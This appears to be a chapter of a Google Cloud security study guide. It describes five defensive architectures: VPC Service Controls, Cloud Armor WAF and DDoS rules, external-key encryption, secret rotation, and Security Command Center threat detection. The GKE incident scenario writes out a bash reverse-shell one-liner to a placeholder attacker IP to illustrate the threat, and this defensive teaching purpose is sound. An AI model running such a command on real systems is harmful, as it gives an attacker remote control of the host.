# Real-World Scenarios - GCP Security: Cloud Armor, KMS & Security Command Center

Production GCP security is never built on a single control—it relies on **defense-in-depth** combining cryptographic boundaries, API perimeters, edge mitigation, secret lifecycle automation, and runtime detection. Below are five enterprise architectures modeled directly on real regulated production deployments.

---

## Scenario 1: Preventing Data Exfiltration from a Regulated BigQuery Data Lake

### Problem Statement
A healthcare analytics company stores 80 TB of HIPAA-regulated patient claims inside BigQuery and Cloud Storage in project `prod-health-datalake`. Data scientists need SQL access from corporate laptops, and an internal Dataflow pipeline processes batch files from private GKE/Compute workers. Security auditors found two critical risks:
1. A compromised data scientist account (or stolen SA token) could run `bq extract` from a home IP and export patient tables to a personal GCP bucket (`gs://attacker-exfil`).
2. A compromised internal worker VM could invoke unrestricted Google APIs (e.g., personal Google Drive) to exfiltrate records.

### Architecture Diagram
```text
[Corp Laptop (Chrome Endpoint Verification + Corp NAT 198.51.100.0/24)]
                 │  (Matches Access Level: corp_managed_devices)
                 ▼
+========================================================================+
| VPC SERVICE CONTROLS PERIMETER: hipaa_datalake_perimeter (ENFORCED)    |
| Restricted Services: bigquery, storage, cloudkms, secretmanager        |
| VPC Accessible Services: RESTRICTED-SERVICES only                      |
|                                                                        |
|  [Private VPC: prod-analytics-vpc]     [Managed Data Plane]            |
|  - No External IPs                     - BigQuery (CMEK Encrypted)     |
|  - Private Google Access ON            - GCS Staging Buckets (CMEK)    |
|  - Cloud DNS: *.googleapis.com ──────► - restricted.googleapis.com     |
|    -> 199.36.153.4/30                    (199.36.153.4/30)             |
|                                                                        |
+========================================================================+
         │                                               │
  [Stolen Token from Home IP]                    [Copy to gs://attacker-exfil]
         X  BLOCKED (No Access Level)                    X  BLOCKED (Cross-Perimeter)
```

### Production Solution
1. **Enforce Private `restricted.googleapis.com` Routing:** Configure a Cloud DNS private zone for `googleapis.com` mapping `*.googleapis.com` CNAME -> `restricted.googleapis.com` (`199.36.153.4/30`), enable Private Google Access on all subnets, and delete default `0.0.0.0/0` internet routes for worker subnets.
2. **Roll Out VPC-SC in Dry-Run Mode First:** Create `hipaa_datalake_perimeter` in **Dry-Run (`spec`)** protecting `prod-health-datalake` and `prod-kms-security`, restricting `bigquery.googleapis.com`, `storage.googleapis.com`, `cloudkms.googleapis.com`, and `dataflow.googleapis.com`, with `vpcAccessibleServices = RESTRICTED-SERVICES`.
3. **Define Context-Aware Access Levels & Targeted Ingress/Egress:**
   - Attach an Access Level requiring **both** Corporate NAT CIDR (`198.51.100.0/24`) **and** Chrome Endpoint Verification (disk encryption + corporate-owned OS).
   - Add a narrow **Egress Rule** permitting solely `artifactregistry.googleapis.com` reads from the central CI/CD build project so Dataflow Flex Templates can launch.
4. **Enforce After 14 Days of Clean Dry-Run Logs:** Verify zero unexpected violations in Cloud Audit Logs (`protoPayload.metadata.dryRun=true`), then promote `spec` to `status` (Enforced Mode). Even a `roles/owner` principal can no longer copy data outside the perimeter.

---

## Scenario 2: Multi-Layered E-Commerce DDoS & OWASP WAF Defense

### Problem Statement
A global retail storefront running on GKE + Cloud CDN behind a Global External Application Load Balancer prepares for a Black Friday flash sale. Previous events suffered:
- 400k RPS L7 HTTP floods targeting `/api/v1/checkout` that autoscaled GKE nodes and generated a \$45,000 surprise compute bill.
- Automated credential-stuffing bots hitting `/api/v1/auth/login` from rotating residential proxies and Tor exit nodes.
- Scrapers attempting SQL injection against product search filters and geo-restricted media downloads served through Cloud CDN.

### Architecture Diagram
```text
[Global Traffic: Legitimate Shoppers + Botnets + SQLi + Tor]
                           │
                           ▼ (Google Front End — 100+ PoPs)
+----------------------------------------------------------------------+
| Layer 1: Cloud Armor EDGE Policy (Pre-CDN Cache!)                    |
|   - Geo-block embargoed regions & Tor exit nodes before CDN serve    |
+----------------------------------------------------------------------+
                           │
             [Cloud CDN Cache] ──(Hit)──► Static Catalog Assets
                           │ (Miss / Dynamic API)
                           ▼
+----------------------------------------------------------------------+
| Layer 2: Cloud Armor BACKEND Policy (Cloud Armor Enterprise)         |
|   - Adaptive Protection ML: Auto-generates WAF rule on L7 surge      |
|   - Rate-Based Ban: /api/v1/auth/login (>15 req/min -> 15m ban)      |
|   - reCAPTCHA Enterprise Challenge on /api/v1/checkout (score < 0.5) |
|   - OWASP ModSecurity CRS (SQLi/XSS/RCE/CVE-Canary, tuned Level 2)   |
+----------------------------------------------------------------------+
                           │
                           ▼
              [GKE Ingress / Gateway -> Checkout Pods]
```

### Production Solution
1. **Subscribe to Cloud Armor Enterprise:** Enables **Adaptive Protection** (ML L7 DDoS anomaly detection + auto-deployed signature rules), **Google Threat Intelligence** (`iplist-tor-exit-nodes`), **24/7 DDoS Response Support**, and **DDoS Bill Protection** (protecting against unexpected autoscaling spikes).
2. **Attach an Edge Security Policy (`CLOUD_ARMOR_EDGE`)** to the Cloud CDN Backend Bucket & Backend Service so geo-fencing and Threat Intelligence IP blocks run *before* Cloud CDN cache hits.
3. **Configure Tuned Backend Security Policy (`CLOUD_ARMOR`):**
   - Deploy `sqli-v33-stable`, `xss-v33-stable`, `rce-v33-stable`, and `cve-canary` in **Preview Mode** 2 weeks prior to Black Friday; inspect `previewSecurityPolicy` logs and add `opt_out_rule_ids` for any rich-text false positives before switching to `deny-403`.
   - Enforce **`rate_based_ban`** (`15 req / 60s`, `ban_duration_sec = 900`, `enforce_on_key = IP`) on `/api/v1/auth/login`.
   - Enforce **reCAPTCHA Enterprise** action token verification (`token.recaptcha_action.score < 0.5`) on `/api/v1/checkout` to neutralize residential-proxy scalper bots without penalizing genuine shoppers.

---

## Scenario 3: Financial Services Sovereign Encryption with Cloud EKM & CMEK Org Policies

### Problem Statement
A European tier-1 bank migrating core payment settlement ledgers to GCP (BigQuery, Cloud SQL, GCS, and GKE) must comply with strict national financial regulator mandates:
1. Encryption keys must remain physically outside Google's data centers inside the bank's own Thales CipherTrust HSM cluster in Frankfurt.
2. Every cryptographic unwrap initiated by Google must carry a verifiable business justification and allow an immediate external cryptographic kill-switch.
3. No developer may accidentally provision a non-CMEK bucket/database or create software-only keys.

### Architecture Diagram
```text
[Frankfurt On-Premises HSM]                 [GCP Central KMS Project: bank-kms-eu]
+---------------------------+               +------------------------------------+
| Thales CipherTrust EKM    |◄─ Private ───►| Cloud KMS EkmConnection            |
| (External Key Custody)    |  Interconnect | (EXTERNAL_VPC in europe-west3)     |
| + Key Access Justification|  + PSC        | CryptoKey: ledger-ekm-key          |
|   Policy Approval Engine  |               +------------------------------------+
+---------------------------+                              ▲
                                                           │ roles/cloudkms.
     Org Policies (Enforced on Prod Folder):               │ cryptoKeyEncrypterDecrypter
     - gcp.restrictNonCmekServices                         │ (Service Agents ONLY)
     - gcp.restrictCmekCryptoKeyProjects    +------------------------------------+
     - cloudkms.allowedProtectionLevels     | Workload Project: bank-payments-eu |
                                            | [GCS] [BigQuery] [Cloud SQL]       |
                                            | + Confidential GKE Nodes (AMD SEV) |
                                            +------------------------------------+
```

### Production Solution
1. **Strict Separation of Duties:** Isolate all KMS resources inside a locked-down `bank-kms-eu` project accessible only to Key Custodians (`roles/cloudkms.admin`, who have zero access to payment data). Application teams hold zero IAM permissions inside `bank-kms-eu`.
2. **Deploy Cloud EKM over Private VPC (`EXTERNAL_VPC`):** Establish redundant Dedicated Interconnect links to Frankfurt and register an `EkmConnection` using Private Service Connect so DEK wrap/unwrap calls never traverse the public internet.
3. **Enable Key Access Justifications (KAJ):** Configure Thales CipherTrust to automatically permit `CUSTOMER_INITIATED_ACCESS` and `GOOGLE_INITIATED_SERVICE` while alerting/blocking unauthorized administrative access reasons.
4. **Lock Down Compliance with Organization Policies:**
   - `constraints/gcp.restrictNonCmekServices` denying non-CMEK `storage.googleapis.com`, `bigquery.googleapis.com`, `sqladmin.googleapis.com`, and `compute.googleapis.com`.
   - `constraints/gcp.restrictCmekCryptoKeyProjects` allowing keys strictly from `under:projects/bank-kms-eu`.
   - `constraints/cloudkms.allowedProtectionLevels` allowing strictly `EXTERNAL_VPC` and `HSM`.
5. **Add Encryption-in-Use:** Run payment-settlement microservices on **Confidential GKE Nodes (AMD SEV-SNP)** so sensitive IBAN/account data remains encrypted even inside RAM during execution.

---

## Scenario 4: Zero-Downtime Automated Database Password Rotation

### Problem Statement
An enterprise SaaS platform runs 40 Cloud Run microservices connecting to Cloud SQL (PostgreSQL). Compliance requires rotating all database passwords every **30 days** with zero connection drops, zero manual ticket handling, and full auditability of every credential read.

### Architecture Diagram
```text
[Secret Manager: orders-db-creds]            [Pub/Sub: secret-rotation-topic]
  - Alias "prod" -> Version 7     ──30d──►   Publishes SECRET_ROTATE event
  - CMEK + User-Managed Replication                        │
                 ▲                                         ▼
                 │ 3. Add Version 8          [Cloud Run Service: db-rotator]
                 │    Verify & flip          1. Reads current active user (app_a)
                 │    "prod" -> Version 8    2. Alters inactive user (app_b) password
                 └────────────────────────── 3. Tests PostgreSQL login as app_b
                                                           │
                                                           ▼
                                             [Cloud SQL PostgreSQL]
                                             - app_a (draining old connections)
                                             - app_b (new active connections)
```

### Production Solution
1. **Alternating Dual-User Architecture:** Provision two identical least-privilege PostgreSQL roles (`orders_app_a` and `orders_app_b`). Store the active credential JSON (`{"user":"orders_app_a","password":"..."}`) in Secret Manager, pinned via named Version Alias **`prod`**.
2. **Event-Driven Rotation Schedule:** Configure `rotation_period = "2592000s"` (30 days) on the Secret and attach Pub/Sub topic `secret-rotation-topic`. Grant `roles/secretmanager.secretVersionAdder` + `roles/secretmanager.secretVersionManager` to the dedicated `db-rotator` Cloud Run Service Account.
3. **Zero-Downtime Cutover:** When `SECRET_ROTATE` arrives, `db-rotator` rotates the *standby* DB user (`orders_app_b`), validates a live `SELECT 1` connection, adds Version 8 to Secret Manager, and atomically flips the `prod` alias from Version 7 to Version 8.
4. **Live Reload & Audit:** Cloud Run services mount `/secrets/db/creds.json` via `tmpfs` volume (`orders-db-creds:prod`) and refresh connection pools on file change/pool recycle. After 24 hours, a cleanup step disables Version 7. Enable **Data Access Audit Logs (`DATA_READ`)** on `secretmanager.googleapis.com` to record every access.

---

## Scenario 5: Detecting & Remediating a Compromised GKE Pod Reverse Shell

### Problem Statement
An internet-facing Java microservice running in GKE contains an unpatched Log4j/Spring RCE vulnerability. An attacker exploits the endpoint, drops a static binary into `/tmp/pwn`, and spawns an interactive reverse shell (`/bin/sh -i >& /dev/tcp/198.51.100.77/4444 0>&1`) attempting to query the GKE metadata server for IAM tokens to pivot into BigQuery.

### Architecture Diagram
```text
[Attacker RCE -> /tmp/pwn -> Reverse Shell inside GKE Pod]
                           │
                           ▼ (COS Kernel eBPF — Zero Sidecar Agent!)
+----------------------------------------------------------------------+
| SCC Container Threat Detection (CTD)                                 |
|  Detects in <5s:                                                     |
|   1. Execution: Added Binary Executed (/tmp/pwn)                     |
|   2. Execution: Reverse Shell (/bin/sh -> 198.51.100.77:4444)        |
|  + Attack Path Simulation flags toxic path to BigQuery PII!          |
+----------------------------------------------------------------------+
                           │
                           ▼ (SCC Continuous Export -> Pub/Sub)
+----------------------------------------------------------------------+
| Automated SOAR / Cloud Run Responder                                 |
|  1. Labels Pod `quarantine=true` -> K8s NetworkPolicy drops ALL      |
|     egress & ingress instantly (preserves pod memory for forensics!) |
|  2. PagerDuty SEV-1 + Jira Ticket + Cloud Logging Snapshot           |
|  3. Revokes compromised Workload Identity SA sessions                |
+----------------------------------------------------------------------+
```

### Production Solution
1. **Enable SCC Premium/Enterprise + GKE Container Threat Detection:** Run GKE nodes on **Container-Optimized OS (COS)** with Workload Protection enabled. CTD inspects Linux syscalls at the kernel level—making it invisible to and unkillable by the attacker inside the container.
2. **Preventive Hardening (Choke Point Remediation via Attack Path Simulation):** Prior to any incident, use SCC Attack Path Simulation to verify that **GKE Workload Identity Federation** is enforced (blocking access to the Node's overly broad Compute Engine metadata token), container filesystems are `readOnlyRootFilesystem: true`, and **Binary Authorization** blocks unsigned images.
3. **Real-Time Automated Quarantine via Pub/Sub Export:** Configure `google_scc_notification_config` filtering `findingClass="THREAT" AND severity="CRITICAL"` into Pub/Sub. A Cloud Run SOAR function parses the finding's `kubernetes.pods.name` and namespace, patches the compromised pod with label `security.corp/quarantine=true` (matching a deny-all Kubernetes `NetworkPolicy` that cuts off the reverse shell without destroying volatile forensic state), and alerts the SOC team in under 15 seconds.

---

| Previous | Index | Next |
| :--- | :---: | ---: |
| [← 06 - Secret Manager Centralized Secret Management and Rotation](./06-Secret-Manager-Centralized-Secret-Management-and-Rotation.md) | [Index](../../../README.md) | [08 - Troubleshooting →](./08-Troubleshooting.md) |
